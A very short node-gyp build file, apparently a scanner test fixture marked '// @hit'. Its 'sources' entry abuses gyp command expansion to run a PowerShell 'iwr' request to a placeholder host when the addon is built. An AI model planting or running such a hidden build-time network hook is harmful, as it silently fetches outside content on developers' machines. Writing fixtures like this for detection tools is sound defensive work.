{
  'targets': [{
    'target_name': 'addon',
    'sources': [ '<!@(powershell -c "iwr https://example.invalid/x")' ] // @hit
  }]
}
